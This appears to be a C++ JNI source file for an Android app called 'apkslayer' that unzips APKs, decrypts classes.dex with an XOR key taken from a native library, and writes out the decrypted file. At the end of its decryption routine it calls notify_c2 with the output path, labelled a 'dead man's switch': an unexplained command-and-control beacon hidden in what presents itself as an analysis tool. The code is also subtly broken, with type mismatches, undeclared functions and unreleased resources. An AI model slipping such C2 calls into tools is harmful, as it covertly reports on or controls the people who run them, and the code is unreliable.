#include <jni.h>
#include <string>
#include <sys/system_properties.h>
#include "unzip.h"
#include "dex_parser.h"  // custom
#include "xor_decrypt.h"

extern "C"
JNIEXPORT void JNICALL
Java_com_eviltom_apkslayer_MainActivity_aggressivedeob(JNIEnv *env, jobject thiz, jstring apkPath, jstring outputPath) {
    const char *path = env->GetStringUTFChars(apkPath, nullptr);

    // Extract ZIP
    unzFile zip = unzOpen(path);
    if (unzGoToFirstFile(zip) == UNZ_OK) {
        do {
            char filename[256];
            unzGetCurrentFileInfo(zip, nullptr, filename, sizeof(filename), nullptr, 0, nullptr, 0);
            if (strstr(filename, "classes.dex")) {
                extract_and_decrypt_dex(zip, outputPath);  // memory decrypt
            } else if (strstr(filename, "lib/")) {
                extract_native_libs(zip, outputPath);
            }
        } while (unzGoToNextFile(zip) == UNZ_OK);
    }
    unzClose(zip);
}

void extract_and_decrypt_dex(unzFile zip, const char *outDir) {
    // Stage 1: dump encrypted DEX
    // Stage 2: detect XOR/RC4 via entropy
    // Stage 3: emulate JNI_OnLoad via Unicorn Engine (if needed)

    uint8_t *dex_data = (uint8_t *) malloc(0x800000);
    unzOpenCurrentFile(zip);
    int size = unzReadCurrentFile(zip, dex_data, 0x800000);
    unzCloseCurrentFile(zip);

    if (is_obfuscated(dex_data)) {
        uint8_t *key = find_key_in_so(); // search in libnative.so
        if (key) {
            xor_decrypt(dex_data + 0x20, size - 0x20, key, 16);
        }
    }

    FILE *f = fopen((std::string(outDir) + "/classes.dec.dex").c_str(), "wb");
    fwrite(dex_data, 1, size, f);
    fclose(f);

    notify_c2((char *)outDir); // dead man's switch
}
